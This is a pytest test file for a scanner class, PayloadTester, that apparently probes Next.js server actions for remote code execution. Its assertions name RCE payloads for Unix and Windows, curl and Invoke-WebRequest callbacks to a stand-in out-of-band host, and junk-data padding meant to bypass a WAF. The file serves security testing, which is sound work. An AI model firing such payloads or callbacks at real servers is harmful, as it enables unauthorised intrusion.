"""
Unit tests for PayloadTester
"""

import pytest
from unittest.mock import Mock, patch
from src.scanner.payloads import PayloadTester


class TestPayloadTester:
    """Tests for PayloadTester class"""

    def test_init_default_values(self):
        """Test PayloadTester initializes with default values"""
        tester = PayloadTester()
        assert tester.callback_url is None
        assert tester.waf_junk_size == 128 * 1024
        assert tester.timeout == 15
        assert tester.researcher is None

    def test_init_custom_values(self):
        """Test PayloadTester initializes with custom values"""
        tester = PayloadTester(
            callback_url="https://webhook.site/test",
            waf_junk_size=64 * 1024,
            timeout=30,
            researcher="testresearcher"
        )
        assert tester.callback_url == "https://webhook.site/test"
        assert tester.waf_junk_size == 64 * 1024
        assert tester.timeout == 30
        assert tester.researcher == "testresearcher"

    def test_generate_junk_data_default_size(self):
        """Test junk data generation with default size"""
        tester = PayloadTester()
        junk = tester.generate_junk_data()
        assert len(junk) == tester.waf_junk_size
        assert isinstance(junk, str)

    def test_generate_junk_data_custom_size(self):
        """Test junk data generation with custom size"""
        tester = PayloadTester()
        junk = tester.generate_junk_data(size=1000)
        assert len(junk) == 1000

    def test_generate_junk_data_contains_valid_chars(self):
        """Test junk data contains only alphanumeric characters"""
        tester = PayloadTester()
        junk = tester.generate_junk_data(size=1000)
        assert junk.isalnum()

    def test_build_rce_payload_unix_without_callback(self):
        """Test Unix RCE payload generation without callback"""
        tester = PayloadTester()
        payload = tester.build_rce_payload_unix()

        assert 'headers' in payload
        assert 'body' in payload
        assert 'boundary' in payload
        assert payload['headers']['Content-Type'].startswith('multipart/form-data')
        assert payload['headers']['Next-Action'] == 'x'
        assert 'sh -c "echo $((41*271))"' in payload['body']

    def test_build_rce_payload_unix_with_callback(self):
        """Test Unix RCE payload generation with callback"""
        tester = PayloadTester(callback_url="https://callback.test")
        payload = tester.build_rce_payload_unix()

        assert 'curl -s https://callback.test' in payload['body']

    def test_build_rce_payload_windows_without_callback(self):
        """Test Windows RCE payload generation without callback"""
        tester = PayloadTester()
        payload = tester.build_rce_payload_windows()

        assert 'headers' in payload
        assert 'body' in payload
        assert 'powershell -c "41*271"' in payload['body']

    def test_build_rce_payload_windows_with_callback(self):
        """Test Windows RCE payload generation with callback"""
        tester = PayloadTester(callback_url="https://callback.test")
        payload = tester.build_rce_payload_windows()

        assert 'Invoke-WebRequest' in payload['body']
        assert 'https://callback.test' in payload['body']

    def test_build_payload_includes_researcher_header(self):
        """Test that researcher header is included when set"""
        tester = PayloadTester(researcher="bugbounty_hunter")
        payload = tester.build_rce_payload_unix()

        assert payload['headers'].get('X-Bug-Bounty-Handle') == "bugbounty_hunter"

    def test_check_rce_success_with_expected_result(self):
        """Test RCE success check finds expected result"""
        tester = PayloadTester()

        mock_response = Mock()
        mock_response.text = "Some output 11111 more output"

        assert tester._check_rce_success(mock_response) is True

    def test_check_rce_success_quoted_result(self):
        """Test RCE success check finds quoted result"""
        tester = PayloadTester()

        mock_response = Mock()
        mock_response.text = '{"result": "11111"}'

        assert tester._check_rce_success(mock_response) is True

    def test_check_rce_success_no_result(self):
        """Test RCE success check returns False when result not found"""
        tester = PayloadTester()

        mock_response = Mock()
        mock_response.text = "Error: Command not found"

        assert tester._check_rce_success(mock_response) is False

    def test_check_rce_success_empty_response(self):
        """Test RCE success check handles empty response"""
        tester = PayloadTester()

        mock_response = Mock()
        mock_response.text = ""

        assert tester._check_rce_success(mock_response) is False

    def test_check_rce_success_none_response(self):
        """Test RCE success check handles None response"""
        tester = PayloadTester()
        assert tester._check_rce_success(None) is False

    def test_add_waf_bypass(self):
        """Test WAF bypass junk data is added to payload"""
        tester = PayloadTester(waf_junk_size=1000)
        original_payload = {
            'headers': {'Content-Type': 'test'},
            'body': 'original_body'
        }

        modified = tester._add_waf_bypass(original_payload)

        assert len(modified['body']) == 1000 + len('original_body')
        assert modified['body'].endswith('original_body')
        assert modified['headers'] == original_payload['headers']

    def test_get_stats_initial(self):
        """Test stats are initially zero"""
        tester = PayloadTester()
        stats = tester.get_stats()

        assert stats['rce_confirmed_count'] == 0
        assert stats['os_fingerprints'] == {}
        assert stats['successful_payloads'] == {}

    def test_expected_result_constant(self):
        """Test the expected math result is correct"""
        tester = PayloadTester()
        assert tester.MATH_A * tester.MATH_B == tester.EXPECTED_RESULT
        assert tester.EXPECTED_RESULT == 11111

    @patch('src.scanner.payloads.requests.post')
    def test_send_payload_success(self, mock_post):
        """Test successful payload sending"""
        tester = PayloadTester()

        mock_response = Mock()
        mock_response.status_code = 200
        mock_response.text = "response"
        mock_post.return_value = mock_response

        payload_data = tester.build_rce_payload_unix()
        response = tester._send_payload("http://target.com/_next/rsc", payload_data)

        assert response is not None
        assert response.status_code == 200
        mock_post.assert_called_once()

    @patch('src.scanner.payloads.requests.post')
    def test_send_payload_failure(self, mock_post):
        """Test payload sending handles failures"""
        tester = PayloadTester()

        import requests
        mock_post.side_effect = requests.exceptions.ConnectionError("Connection refused")

        payload_data = tester.build_rce_payload_unix()
        response = tester._send_payload("http://target.com/_next/rsc", payload_data)

        assert response is None
